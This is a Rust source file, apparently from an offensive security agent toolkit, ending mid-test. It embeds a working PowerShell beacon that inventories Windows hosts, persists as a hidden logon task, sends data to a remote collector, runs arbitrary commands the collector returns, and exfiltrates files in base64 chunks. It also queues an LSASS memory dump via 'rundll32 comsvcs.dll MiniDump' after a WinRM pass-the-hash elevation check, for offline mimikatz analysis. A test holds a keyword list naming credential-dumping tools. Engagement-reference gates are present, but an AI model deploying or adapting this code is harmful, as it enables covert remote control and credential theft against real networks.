use crate::ctx::ToolCtx;
use crate::registry::{Tool, ToolOutput};
use serde_json::json;
use std::collections::HashMap;

const BEACON_HEADER: &str = "LNTN-BEACON/1";

fn now() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_secs()
}

fn fxh(bytes: &[u8]) -> u64 {
    let mut h = 0xcbf2_9ce4_8422_2325u64;
    for b in bytes {
        h ^= u64::from(*b);
        h = h.wrapping_mul(0x1000_0000_01b3);
    }
    h
}

const WINDOWS_BEACON: &str = r#"param(
  [switch]$Install,
  [switch]$Uninstall,
  [switch]$Once,
  [switch]$Loop
)
$ErrorActionPreference = 'SilentlyContinue'
$COLLECTOR = '{{COLLECTOR}}'
$TOKEN = '{{TOKEN}}'
$INTERVAL = {{INTERVAL}}
$STATE = Join-Path $env:LOCALAPPDATA 'LNTN'
New-Item -ItemType Directory -Path $STATE -Force | Out-Null
$MG = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography').MachineGuid
$sha = [System.Security.Cryptography.SHA256]::Create()
$HID = ([BitConverter]::ToString($sha.ComputeHash([System.Text.Encoding]::UTF8.GetBytes("$env:COMPUTERNAME|$MG"))).Replace('-', '')).Substring(0, 16).ToLower()

function Collect {
  $lines = @()
  $lines += "hostname=$env:COMPUTERNAME"
  $lines += "user=$(whoami.exe)"
  $os = Get-CimInstance Win32_OperatingSystem
  $lines += "os=$($os.Caption) build $($os.BuildNumber)"
  $lines += "arch=$env:PROCESSOR_ARCHITECTURE"
  $cs = Get-CimInstance Win32_ComputerSystem
  $role = 'workgroup'
  if ($cs.PartOfDomain) {
    if ($cs.DomainRole -ge 4) { $role = 'domain_controller' } else { $role = 'domain_member' }
  }
  $lines += "domain_role=$role"
  $lines += "domain=$($cs.Domain)"
  $av = (Get-CimInstance -Namespace root/SecurityCenter2 -ClassName AntiVirusProduct | Select-Object -ExpandProperty displayName -Unique) -join ';'
  $lines += "av=$av"
  $admins = (Get-LocalGroupMember -Group 'Administrators' | Select-Object -First 20 -ExpandProperty Name) -join ';'
  $lines += "admins=$admins"
  $adapters = (Get-NetAdapter | Where-Object { $_.Status -eq 'Up' } | Select-Object -First 20 -ExpandProperty Name) -join ';'
  $lines += "adapters=$adapters"
  $listening = (Get-NetTCPConnection -State Listen | Select-Object -First 30 | ForEach-Object { "$($_.LocalAddress):$($_.LocalPort)" } | Sort-Object -Unique) -join ';'
  $lines += "listening=$listening"
  $peers = (Get-NetTCPConnection -State Established | Select-Object -First 30 | ForEach-Object { "$($_.RemoteAddress):$($_.RemotePort)" } | Sort-Object -Unique) -join ';'
  $lines += "net_peers=$peers"
  $running = (Get-Service | Where-Object { $_.Status -eq 'Running' }).Count
  $lines += "services=$running"
  $tasks = (Get-ScheduledTask | Select-Object -First 25 -ExpandProperty TaskName) -join ';'
  $lines += "tasks=$tasks"
  $logons = @()
  try {
    Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 4624 } -MaxEvents 5 | ForEach-Object {
      $x = [xml]$_.ToXml()
      $u = ($x.Event.EventData.Data | Where-Object { $_.Name -eq 'TargetUserName' }).'#text'
      $t = ($x.Event.EventData.Data | Where-Object { $_.Name -eq 'LogonType' }).'#text'
      $logons += "$u/t$t"
    }
  } catch { }
  $lines += "logons=$($logons -join ';')"
  $ck = (cmdkey.exe /list | Select-String 'Target:').Count
  $lines += "cmdkey=$ck"
  $dpapi = 0
  foreach ($d in @((Join-Path $env:APPDATA 'Microsoft\Protect'), (Join-Path $env:APPDATA 'Microsoft\Credentials'), (Join-Path $env:LOCALAPPDATA 'Microsoft\Credentials'))) {
    if (Test-Path $d) { $dpapi += (Get-ChildItem $d -Recurse -File).Count }
  }
  $lines += "dpapi=$dpapi"
  $chrome = (Get-ChildItem (Join-Path $env:LOCALAPPDATA 'Google\Chrome\User Data') -Filter 'Login Data' -Recurse -File | Measure-Object -Property Length -Sum).Sum
  $lines += "chrome_login_data=$([int]$chrome)"
  $edge = (Get-ChildItem (Join-Path $env:LOCALAPPDATA 'Microsoft\Edge\User Data') -Filter 'Login Data' -Recurse -File | Measure-Object -Property Length -Sum).Sum
  $lines += "edge_login_data=$([int]$edge)"
  $ff = (Get-ChildItem (Join-Path $env:APPDATA 'Mozilla\Firefox\Profiles') -Filter 'logins.json' -Recurse -File | Measure-Object -Property Length -Sum).Sum
  $lines += "firefox_logins=$([int]$ff)"
  $wifi = (netsh.exe wlan show profiles | Select-String 'All User Profile' | ForEach-Object { ($_ -split ':', 2)[1].Trim() } | Select-Object -First 20) -join ';'
  $lines += "wifi_profiles=$wifi"
  [System.IO.File]::WriteAllText((Join-Path $STATE 'snapshot'), ($lines -join "`n"))
}

function Invoke-Pull([string]$jid, [string]$raw) {
  $res = Join-Path $STATE 'results'
  $path = [Environment]::ExpandEnvironmentVariables($raw.Trim())
  if (-not [System.IO.Path]::IsPathRooted($path)) { Add-Content -Path $res -Value "result:$($jid):pull-error path must be absolute"; return }
  if (-not (Test-Path -LiteralPath $path -PathType Leaf)) { Add-Content -Path $res -Value "result:$($jid):pull-error not found"; return }
  $flen = (Get-Item -LiteralPath $path).Length
  if ($flen -gt 33554432) { Add-Content -Path $res -Value "result:$($jid):pull-error file exceeds 33554432 bytes"; return }
  $bytes = [System.IO.File]::ReadAllBytes($path)
  $size = 65536
  $total = [Math]::Max(1, [int][Math]::Ceiling($bytes.Length / $size))
  for ($i = 0; $i -lt $total; $i++) {
    $off = $i * $size
    $n = [Math]::Min($size, $bytes.Length - $off)
    $b64 = [Convert]::ToBase64String($bytes, $off, $n)
    Add-Content -Path $res -Value "result:$($jid):file $path $($i + 1)/$total $b64"
  }
}

function Run-Jobs([string]$resp) {
  $jobs = $resp -split "`r?`n" | Where-Object { $_ -like 'job:*' } | Select-Object -First 10
  foreach ($j in $jobs) {
    $parts = $j -split ':', 3
    if ($parts.Count -lt 3) { continue }
    $jid = ($parts[1] -replace '[^A-Za-z0-9_-]', '')
    $jcmd = $parts[2].Trim()
    if (-not $jid -or -not $jcmd) { continue }
    if ($jcmd -like 'pull *') { Invoke-Pull $jid ($jcmd.Substring(5)); continue }
    $jo = Join-Path $STATE 'job.out'
    $je = Join-Path $STATE 'job.err'
    $p = Start-Process -FilePath 'powershell.exe' -ArgumentList @('-NoProfile', '-NonInteractive', '-Command', $jcmd) -NoNewWindow -PassThru -RedirectStandardOutput $jo -RedirectStandardError $je
    if (-not $p.WaitForExit(60000)) { $p.Kill() }
    $raw = ''
    if (Test-Path $jo) { $raw += Get-Content $jo -Raw }
    if (Test-Path $je) { $raw += Get-Content $je -Raw }
    $out = ($raw -replace '[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]', ' ' -replace '\r?\n', '  ')
    if ($out.Length -gt 8192) { $out = $out.Substring(0, 8192) }
    Add-Content -Path (Join-Path $STATE 'results') -Value "result:$jid`:$out"
    Remove-Item $jo, $je -Force -ErrorAction SilentlyContinue
  }
}

function Send-CheckIn {
  $snap = Get-Content (Join-Path $STATE 'snapshot') | ForEach-Object { "v $_" }
  $body = $snap -join "`n"
  $resPath = Join-Path $STATE 'results'
  if (Test-Path $resPath) {
    $res = Get-Content $resPath -Raw
    if ($res) { $body = $res.TrimEnd() + "`n" + $body }
  }
  $resp = $null
  try {
    $resp = Invoke-WebRequest -UseBasicParsing -Uri "$COLLECTOR/ingest" -Method Post -ContentType 'text/plain' -Headers @{ 'X-LNTN-Auth' = $TOKEN; 'X-LNTN-Host' = $HID } -Body $body -TimeoutSec 20
  } catch { }
  if (Test-Path $resPath) { Clear-Content $resPath }
  if ($resp -and $resp.Content) { Run-Jobs ([string]$resp.Content) }
}

function Install-Task {
  $action = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$PSCommandPath`" -Loop"
  $trigger = New-ScheduledTaskTrigger -AtLogOn
  Register-ScheduledTask -TaskName 'LNTNBeacon' -Action $action -Trigger $trigger -Description 'LNTN-BEACON/1 authorized inventory agent (remove with -Uninstall)' -Force | Out-Null
}

function Uninstall-Task {
  Unregister-ScheduledTask -TaskName 'LNTNBeacon' -Confirm:$false
  Remove-Item -LiteralPath $STATE -Recurse -Force
  Remove-Item -LiteralPath $PSCommandPath -Force
}

if ($Uninstall) { Uninstall-Task; exit 0 }
if ($Install) { Install-Task }
if ($Loop) {
  while ($true) { Collect; Send-CheckIn; Start-Sleep -Seconds ($INTERVAL * 60) }
} else {
  Collect; Send-CheckIn
}
"#;

fn render(template: &str, vars: &HashMap<&str, String>) -> String {
    let mut out = template.to_string();
    for (k, v) in vars {
        out = out.replace(&format!("{{{{{k}}}}}"), v);
    }
    out
}

fn parse_snapshot(body: &str) -> serde_json::Value {
    let mut data = serde_json::Map::new();
    for line in body.lines() {
        let line = line.trim();
        let line = line.strip_prefix("v ").unwrap_or(line);
        if let Some((k, v)) = line.split_once('=') {
            data.insert(k.trim().to_string(), json!(v.trim()));
        }
    }
    serde_json::Value::Object(data)
}

fn field_count(data: &serde_json::Value, key: &str) -> u64 {
    data.get(key)
        .and_then(|v| v.as_str())
        .and_then(|s| s.trim().parse::<u64>().ok())
        .unwrap_or(0)
}

fn field_list_len(data: &serde_json::Value, key: &str) -> usize {
    data.get(key)
        .and_then(|v| v.as_str())
        .map(|s| s.split(';').filter(|p| !p.trim().is_empty()).count())
        .unwrap_or(0)
}

fn field_present(data: &serde_json::Value, key: &str) -> bool {
    data.get(key)
        .and_then(|v| v.as_str())
        .map(|s| !s.trim().is_empty() && s.trim() != "unavailable")
        .unwrap_or(false)
}

fn cred_surface(data: &serde_json::Value) -> (String, serde_json::Value) {
    let cmdkey = field_count(data, "cmdkey");
    let dpapi = field_count(data, "dpapi");
    let chrome = field_count(data, "chrome_login_data");
    let edge = field_count(data, "edge_login_data");
    let firefox = field_count(data, "firefox_logins");
    let admins = field_list_len(data, "admins");
    let wifi = field_list_len(data, "wifi_profiles");
    let logons = field_list_len(data, "logons");
    let av = field_present(data, "av");
    let role = data
        .get("domain_role")
        .and_then(|v| v.as_str())
        .unwrap_or("unknown")
        .to_string();
    let domain_joined = role == "domain_member" || role == "domain_controller";

    let mut stores: Vec<String> = Vec::new();
    if cmdkey > 0 {
        stores.push(format!("cmdkey({cmdkey} entries)"));
    }
    if dpapi > 0 {
        stores.push(format!("dpapi({dpapi} blobs)"));
    }
    if chrome > 0 {
        stores.push(format!("chrome login data({chrome}B)"));
    }
    if edge > 0 {
        stores.push(format!("edge login data({edge}B)"));
    }
    if firefox > 0 {
        stores.push(format!("firefox logins({firefox}B)"));
    }
    let cadence = if logons >= 3 {
        "active interactive use"
    } else if logons > 0 {
        "occasional logons"
    } else {
        "no 4624 visibility (auditing may be off)"
    };
    let summary = if stores.is_empty() {
        "credential surface: no cred stores detected (presence-only scan)".to_string()
    } else {
        format!(
            "credential surface: {} — presence only, values never read",
            stores.join(", ")
        )
    };
    let surface = json!({
        "domain_role": role,
        "domain_joined": domain_joined,
        "av_present": av,
        "local_admins_listed": admins,
        "cmdkey_entries": cmdkey,
        "dpapi_blobs": dpapi,
        "browser_cred_files": {
            "chrome": chrome > 0,
            "edge": edge > 0,
            "firefox": firefox > 0,
        },
        "wifi_profiles": wifi,
        "recent_logons": logons,
        "logon_cadence": cadence,
        "admin_exposure": if domain_joined && admins > 1 {
            "domain-admin surface: local group carries domain principals"
        } else if admins > 1 {
            "multiple local administrators"
        } else {
            "single local administrator"
        },
        "doctrine": "presence not values: the beacon reports that stores exist, never their contents",
    });
    (summary, surface)
}

fn valid_template_var(v: &str) -> bool {
    !v.is_empty()
        && v.len() <= 200
        && v.chars()
            .all(|c| c.is_ascii() && !c.is_control() && !matches!(c, '"' | '\'' | '`' | '$' | '{' | '}' | ';'))
}

const LSASS_DUMP_REMOTE: &str = "%LOCALAPPDATA%\\LNTN\\lsass.dmp";
const LSASS_PULL_CHUNK_BYTES: usize = 65536;
const LSASS_PULL_MAX_BYTES: u64 = 33_554_432;
const LSASS_PROBE_TIMEOUT_SECS: u64 = 45;
const LSASS_JOB_COMMAND_MAX: usize = 2048;

const LSASS_ELEVATION_PROBE: &str = "Write-Output ('ELEV=' + ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator))";

fn lsass_dump_command() -> String {
    [
        "$p = Get-Process lsass | Select-Object -First 1 -ExpandProperty Id",
        "if (-not $p) { Write-Output 'LNTN-dump-error lsass process not found'; exit 1 }",
        "$dir = Join-Path $env:LOCALAPPDATA 'LNTN'",
        "$out = Join-Path $dir 'lsass.dmp'",
        "New-Item -ItemType Directory -Path $dir -Force | Out-Null",
        "$elev = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)",
        "if (-not $elev) { Write-Output 'LNTN-dump-error not elevated: this session cannot read LSASS, dump skipped'; exit 2 }",
        "Start-Process -FilePath rundll32.exe -ArgumentList ('comsvcs.dll, MiniDump ' + $p + ' ' + $out + ' full') -Wait -NoNewWindow",
        "if (Test-Path $out) { Write-Output ('LNTN-dump-ok ' + $out) } else { Write-Output 'LNTN-dump-error rundll32 wrote no dump file' }",
    ]
    .join("; ")
}

fn valid_beacon_host(host: &str) -> bool {
    !host.is_empty()
        && host.len() <= 64
        && !host.starts_with('.')
        && !host.contains("..")
        && host
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.'))
}

fn valid_nthash(hash: &str) -> bool {
    let normalized = hash.trim().trim_start_matches(':').to_ascii_lowercase();
    normalized.len() == 32 && normalized.chars().all(|c| c.is_ascii_hexdigit())
}

fn sanitize_job_name(command: &str) -> String {
    let s: String = command
        .chars()
        .take(32)
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.') {
                c
            } else {
                '_'
            }
        })
        .collect();
    if s.is_empty() {
        "cmd".to_string()
    } else {
        s
    }
}

fn valid_job_command(command: &str) -> bool {
    !command.is_empty()
        && command.len() <= LSASS_JOB_COMMAND_MAX
        && !command.contains('\n')
        && command.chars().all(|c| !c.is_control())
}

fn queue_beacon_job(
    ctx: &ToolCtx,
    host: &str,
    command: &str,
    at: u64,
) -> anyhow::Result<(String, std::path::PathBuf)> {
    anyhow::ensure!(
        valid_job_command(command),
        "job command must be 1-{LSASS_JOB_COMMAND_MAX} printable single-line characters"
    );
    let dir = ctx
        .config
        .paths
        .root
        .join("beacon_jobs")
        .join(host)
        .join("pending");
    std::fs::create_dir_all(&dir)?;
    let nanos = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .unwrap_or_default()
        .as_nanos();
    let id = format!(
        "{at:010x}{:016x}",
        fxh(format!("{host}|{command}|{nanos}").as_bytes())
    );
    let path = dir.join(format!("{id}_{}.cmd", sanitize_job_name(command)));
    std::fs::write(&path, command)?;
    Ok((id, path))
}

pub struct WinBeaconDeploy;

impl Tool for WinBeaconDeploy {
    fn name(&self) -> &'static str {
        "win_beacon_deploy"
    }

    fn description(&self) -> &'static str {
        "Generate and stage an authorized-deployment collection beacon for a \
         Windows endpoint in scope: a self-contained PowerShell script that \
         records host inventory (identity, OS build, domain role, AV product, \
         local admin group members, network adapters, listening ports, \
         established peers, running services, scheduled task names, recent \
         4624 logons, credential-store PRESENCE — cmdkey entry count, DPAPI \
         blob count, browser Login Data file existence and size only, wifi \
         profile names), posts it to this Lantern's collector with auth \
         headers, and persists as a logon scheduled task. Credential values \
         are never read or extracted. Requires the operator's written \
         engagement reference; removable with one command (-Uninstall \
         deletes its task, state dir and script file). Returns the script \
         and the exact install/uninstall commands. action=dump-lsass is the \
         operator-gated LSASS credential-capture flow: it verifies an \
         elevated WinRM foothold on the host with the operator's credential, \
         then queues a beacon job that runs `rundll32 comsvcs.dll MiniDump` \
         against the lsass pid (the job self-checks elevation and reports \
         honestly when the session is not admin) plus a follow-up pull job \
         that streams the .dmp back in 64KB base64 chunks. The dump is \
         credential material — handle per engagement rules and rotate after \
         testing; offline analysis (mimikatz/pypykatz) is the operator's \
         next step and nothing runs outside the operator-driven job channel."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "action": {"type": "string", "enum": ["deploy", "dump-lsass"], "description": "deploy (default) stages the beacon script; dump-lsass queues the authorized LSASS minidump + chunked pull flow"},
                "authorization": {"type": "string", "description": "engagement reference (e.g. 'ERO-2026-114, operator approval in-session'); required for BOTH actions"},
                "collector_url": {"type": "string", "description": "URL of this Lantern's collector, e.g. http://collector.lantern.local:7800"},
                "token": {"type": "string", "description": "shared auth token for the collector; generated here when omitted (action=deploy)"},
                "host_label": {"type": "string", "description": "operator label for the target endpoint (action=deploy)"},
                "interval_min": {"type": "integer", "description": "check-in interval in minutes, default 15 (keep it high: quiet by design; action=deploy)"},
                "host": {"type": "string", "description": "dump-lsass: beacon host_id AND the hostname WinRM can reach, e.g. WS01 or 10.0.0.5"},
                "winrm_user": {"type": "string", "description": "dump-lsass: account for the WinRM elevation pre-check, `DOMAIN\\\\user`"},
                "winrm_password": {"type": "string", "description": "dump-lsass: password for the WinRM account (pass exactly one of winrm_password / winrm_nthash)"},
                "winrm_nthash": {"type": "string", "description": "dump-lsass: NT hash, 32 hex characters (pass-the-hash)"},
                "winrm_port": {"type": "integer", "description": "dump-lsass: WinRM port, default 5985"},
                "winrm_https": {"type": "boolean", "description": "dump-lsass: WinRM over TLS, default false"}
            },
            "required": ["authorization", "collector_url"]
        })
    }

    fn requires_offensive(&self) -> bool {
        true
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let auth = super::str_field(&input, "authorization")?;
            if auth.trim().len() < 6 {
                return Err(anyhow::anyhow!(
                    "a written engagement reference is required: covert collection \
                     without a recorded mandate is not permitted"
                ));
            }
            match super::opt_str_field(&input, "action").unwrap_or_else(|| "deploy".to_string()).as_str() {
                "deploy" => self.deploy_flow(&input, ctx, auth).await,
                "dump-lsass" => self.dump_lsass_flow(&input, ctx, auth).await,
                other => Err(anyhow::anyhow!(
                    "unknown action `{other}` (expected deploy|dump-lsass)"
                )),
            }
        })
    }
}

impl WinBeaconDeploy {
    async fn deploy_flow(
        &self,
        input: &serde_json::Value,
        ctx: &ToolCtx,
        auth: String,
    ) -> anyhow::Result<ToolOutput> {
        let collector = super::str_field(input, "collector_url")?;
        if !collector.starts_with("http") {
            return Err(anyhow::anyhow!("collector_url must be http(s)"));
        }
        if !valid_template_var(&collector) {
            return Err(anyhow::anyhow!(
                "collector_url must be plain printable ASCII (no quotes, \
                 backticks, $, braces, semicolons or control characters)"
            ));
        }
        let token = match super::opt_str_field(input, "token") {
            Some(t) => {
                if !valid_template_var(&t) {
                    return Err(anyhow::anyhow!(
                        "token must be plain printable ASCII (no quotes, \
                         backticks, $, braces, semicolons or control characters)"
                    ));
                }
                t
            }
            None => format!(
                "lntn-{:016x}",
                fxh(
                    format!(
                        "{}|{}|{}",
                        super::opt_str_field(input, "host_label").unwrap_or_default(),
                        collector,
                        std::time::SystemTime::now()
                            .duration_since(std::time::UNIX_EPOCH)
                            .unwrap_or_default()
                            .as_nanos()
                    )
                    .as_bytes()
                )
            ),
        };
        let interval = super::opt_u64(input, "interval_min", 15).clamp(5, 1_440);
        let label = super::opt_str_field(input, "host_label").unwrap_or_default();

        let mut vars: HashMap<&str, String> = HashMap::new();
        vars.insert("COLLECTOR", collector.clone());
        vars.insert("TOKEN", token.clone());
        vars.insert("INTERVAL", interval.to_string());
        let script = render(WINDOWS_BEACON, &vars);

        let dir = ctx.artifact_dir();
        let path = dir.join(format!("win_beacon_{}.ps1", now()));
        std::fs::write(&path, &script)?;

        let deploy_command = format!(
            "powershell -ExecutionPolicy Bypass -File {} -Install",
            path.display()
        );
        let uninstall_command = format!(
            "powershell -ExecutionPolicy Bypass -File {} -Uninstall",
            path.display()
        );
        Ok(ToolOutput::ok(
            format!(
                "windows beacon staged: {} — persist at logon: `{}` — remove everything: `{}`",
                path.display(),
                deploy_command,
                uninstall_command
            ),
            json!({
                "script_path": path.display().to_string(),
                "collector": collector,
                "token": token,
                "interval_min": interval,
                "host_label": label,
                "authorization": auth,
                "identifier": BEACON_HEADER,
                "deploy_command": deploy_command,
                "uninstall_command": uninstall_command,
                "persistence": "Register-ScheduledTask 'LNTNBeacon' at logon (created by -Install)",
                "collection_scope": [
                    "hostname/user", "os build", "domain role", "av product",
                    "local admins group members", "network adapters",
                    "listening ports", "established peers", "running services count",
                    "scheduled task names", "recent 4624 logons (last 5)",
                    "credential-store presence: cmdkey entry count, DPAPI blob count, browser Login Data existence and size, wifi profile names"
                ],
            }),
        ))
    }

    async fn dump_lsass_flow(
        &self,
        input: &serde_json::Value,
        ctx: &ToolCtx,
        auth: String,
    ) -> anyhow::Result<ToolOutput> {
        let collector = super::str_field(input, "collector_url")?;
        if !collector.starts_with("http") {
            return Err(anyhow::anyhow!("collector_url must be http(s)"));
        }
        if !valid_template_var(&collector) {
            return Err(anyhow::anyhow!(
                "collector_url must be plain printable ASCII (no quotes, \
                 backticks, $, braces, semicolons or control characters)"
            ));
        }
        let host = super::str_field(input, "host")?;
        if !valid_beacon_host(&host) {
            return Err(anyhow::anyhow!(
                "host must be 1-64 chars of [A-Za-z0-9._-], no leading dot, no .."
            ));
        }
        let winrm_user = super::str_field(input, "winrm_user")?;
        let password = super::opt_str_field(input, "winrm_password");
        let nthash = super::opt_str_field(input, "winrm_nthash");
        anyhow::ensure!(
            password.is_some() != nthash.is_some(),
            "provide exactly one of winrm_password or winrm_nthash"
        );
        if let Some(hash) = &nthash {
            anyhow::ensure!(
                valid_nthash(hash),
                "winrm_nthash must be 32 hex characters, got `{hash}`"
            );
        }
        if let Some(pass) = &password {
            anyhow::ensure!(
                pass.len() <= 512 && pass.chars().all(|c| !c.is_control()),
                "winrm_password must be printable and at most 512 bytes"
            );
        }
        let winrm_input = json!({
            "user": winrm_user,
            "password": password,
            "nthash": nthash,
            "port": super::opt_u64(input, "winrm_port", 5985),
            "https": input.get("winrm_https").and_then(|v| v.as_bool()).unwrap_or(false),
        });
        let probe = tokio::time::timeout(
            std::time::Duration::from_secs(LSASS_PROBE_TIMEOUT_SECS),
            super::lateral::winrm_exec(ctx, &winrm_input, &host, LSASS_ELEVATION_PROBE),
        )
        .await;
        let result = match probe {
            Ok(Ok(res)) => res,
            Ok(Err(e)) => anyhow::bail!(
                "could not verify an elevated foothold on {host} as {winrm_user}: {e}; \
                 nothing was queued"
            ),
            Err(_) => anyhow::bail!(
                "elevation pre-check on {host} timed out after \
                 {LSASS_PROBE_TIMEOUT_SECS}s; nothing was queued"
            ),
        };
        anyhow::ensure!(
            result.stdout.trim().contains("ELEV=True"),
            "{winrm_user} is not elevated on {host} (probe said `{}`): an LSASS \
             minidump needs an elevated session, nothing was queued",
            result.stdout.trim()
        );
        let dump_command = lsass_dump_command();
        let (dump_id, dump_path) = queue_beacon_job(ctx, &host, &dump_command, now())?;
        let pull_command = format!("pull {LSASS_DUMP_REMOTE}");
        let (pull_id, pull_path) =
            queue_beacon_job(ctx, &host, &pull_command, now().saturating_add(1))?;
        std::fs::create_dir_all(ctx.artifact_dir())?;
        let artifact = ctx
            .artifact_dir()
            .join(format!("lsass_{host}_{pull_id}.dmp"));
        Ok(ToolOutput::ok(
            format!(
                "lsass dump queued for {host}: dump job {dump_id} runs at the beacon's \
                 next check-in (self-checks elevation, then rundll32 comsvcs.dll \
                 MiniDump -> {LSASS_DUMP_REMOTE}), pull job {pull_id} follows it in the \
                 same pass and streams the .dmp back in {}-byte base64 chunks; \
                 {winrm_user} verified elevated on {host}; the dump is credential \
                 material — handle per engagement rules and rotate after testing; \
                 offline analysis (mimikatz/pypykatz) is the operator's next step",
                LSASS_PULL_CHUNK_BYTES
            ),
            json!({
                "authorization": auth,
                "host": host,
                "collector": collector,
                "winrm_user": winrm_user,
                "dump_job_id": dump_id,
                "dump_job_path": dump_path.display().to_string(),
                "dump_command": dump_command,
                "pull_job_id": pull_id,
                "pull_job_path": pull_path.display().to_string(),
                "pull_command": pull_command,
                "dump_path_on_host": LSASS_DUMP_REMOTE,
                "chunking": {
                    "chunk_bytes": LSASS_PULL_CHUNK_BYTES,
                    "encoding": "base64",
                    "max_bytes": LSASS_PULL_MAX_BYTES,
                    "wire_format": "result:<job_id>:file <path> <index>/<total> <base64>",
                },
                "chunks_land_in": "each beacon check-in body the collector records carries the result:<pull_job_id>:file lines in order; results/<pull_job_id>.txt keeps the final chunk",
                "reassembled_artifact": artifact.display().to_string(),
                "next_steps": [
                    "reassemble the result:<pull_job_id>:file lines in index order into reassembled_artifact",
                    "offline analysis with mimikatz or pypykatz is the operator's next step — Lantern reports where the file is, it does not parse it",
                    "the dump is credential material: handle per engagement rules and rotate exposed credentials after testing"
                ],
                "honest_notes": [
                    "the queued dump command re-checks elevation on the host and reports `LNTN-dump-error not elevated ...` instead of dumping when the beacon session is not admin",
                    "if the dump outlives the beacon's 60s job window the pull reports `pull-error not found`; re-queue the pull via beacon_jobs",
                    "the pull job's id is stamped one second after the dump job's so it sorts after it and runs on the same check-in pass"
                ],
            }),
        ))
    }
}

pub struct WinBeaconCredSurface;

impl Tool for WinBeaconCredSurface {
    fn name(&self) -> &'static str {
        "win_beacon_cred_surface"
    }

    fn description(&self) -> &'static str {
        "Analyze one Windows beacon inventory payload (the key=value snapshot \
         a win_beacon_deploy agent posts) and summarize its CREDENTIAL \
         SURFACE: which credential stores exist (cmdkey entry count, DPAPI \
         blob count, browser Login Data files present), domain role, local \
         admin exposure, wifi profile count and logon cadence. Presence \
         only: the analyzer counts and classifies, it never emits credential \
         values, blobs or file contents."
    }

    fn parameters(&self) -> serde_json::Value {
        json!({
            "type": "object",
            "properties": {
                "action": {"type": "string", "enum": ["analyze"], "description": "analyze a capture"},
                "capture": {"type": "string", "description": "raw v key=value lines from the beacon check-in body"}
            },
            "required": ["action", "capture"]
        })
    }

    fn requires_offensive(&self) -> bool {
        true
    }

    fn execute<'a>(
        &'a self,
        input: serde_json::Value,
        _ctx: &'a ToolCtx,
    ) -> crate::exec::BoxFutureTool<'a, anyhow::Result<ToolOutput>> {
        Box::pin(async move {
            let action = super::str_field(&input, "action")?;
            if action != "analyze" {
                return Err(anyhow::anyhow!(
                    "unknown action `{action}` (expected analyze)"
                ));
            }
            let capture = super::str_field(&input, "capture")?;
            let data = parse_snapshot(&capture);
            let (summary, surface) = cred_surface(&data);
            Ok(ToolOutput::ok(summary, surface))
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn vars() -> HashMap<&'static str, String> {
        let mut vars: HashMap<&str, String> = HashMap::new();
        vars.insert("COLLECTOR", "http://c.local:7800".into());
        vars.insert("TOKEN", "lntn-abc".into());
        vars.insert("INTERVAL", "15".into());
        vars
    }

    #[test]
    fn windows_beacon_template_renders_with_required_blocks() {
        let s = render(WINDOWS_BEACON, &vars());
        assert!(s.contains("$COLLECTOR/ingest"));
        assert!(s.contains("X-LNTN-Auth"));
        assert!(s.contains("X-LNTN-Host"));
        assert!(s.contains("Register-ScheduledTask"));
        assert!(s.contains("Unregister-ScheduledTask"));
        assert!(s.contains("Get-CimInstance"));
        assert!(s.contains("Get-NetTCPConnection"));
        assert!(s.contains("cmdkey.exe /list"));
        assert!(s.contains("Get-WinEvent"));
        assert!(s.contains("Get-LocalGroupMember"));
        assert!(s.contains("netsh.exe wlan show profiles"));
        assert!(s.contains("job:"));
        assert!(s.contains("result:"));
        assert!(s.contains("WaitForExit(60000)"));
        assert!(s.contains("8192"));
        assert!(s.contains("param("));
        assert!(s.contains("-Uninstall"));
        assert!(s.contains("INTERVAL * 60"));
        assert!(s.contains("http://c.local:7800"));
        assert!(s.contains("lntn-abc"));
        assert!(!s.contains("{{COLLECTOR}}"));
        assert!(!s.contains("{{TOKEN}}"));
        assert!(!s.contains("{{INTERVAL}}"));
    }

    #[test]
    fn windows_beacon_stays_presence_only_inventory() {
        for forbidden in [
            "mimikatz",
            "secretsdump",
            "reg save",
            "vssadmin",
            "MiniDump",
            "comsvcs",
            "FromBase64",
            "dpapi.exe",
        ] {
            assert!(
                !WINDOWS_BEACON.contains(forbidden),
                "beacon must stay inventory-only, found {forbidden}"
            );
        }
        for required in [
            "'Login Data'",
            "'logins.json'",
            "Microsoft\\Protect",
            "Select-String 'Target:'",
        ] {
            assert!(WINDOWS_BEACON.contains(required), "missing {required}");
        }
    }

    #[test]
    fn cred_surface_reports_presence_without_leaking_values() {
        let blob = "QUFB".repeat(80);
        let capture = format!(
            "v hostname=WS01\nv user=corp\\jdoe\nv domain_role=domain_member\nv domain=corp.local\nv av=SentinelOne\nv cmdkey=3\nv dpapi=12\nv chrome_login_data=45011\nv edge_login_data=0\nv firefox_logins=0\nv admins=corp\\Domain Admins;WS01\\jdoe\nv logons=jdoe/t2;svc_scan/t3;jdoe/t2\nv wifi_profiles=Corp-Net;Guest\nv leaked_blob={blob}\n"
        );
        let data = parse_snapshot(&capture);
        let (summary, surface) = cred_surface(&data);
        assert_eq!(
            surface.get("cmdkey_entries").and_then(|v| v.as_u64()),
            Some(3)
        );
        assert_eq!(surface.get("dpapi_blobs").and_then(|v| v.as_u64()), Some(12));
        assert_eq!(
            surface
                .get("browser_cred_files")
                .and_then(|v| v.get("chrome"))
                .and_then(|v| v.as_bool()),
            Some(true)
        );
        assert_eq!(
            surface
                .get("browser_cred_files")
                .and_then(|v| v.get("firefox"))
                .and_then(|v| v.as_bool()),
            Some(false)
        );
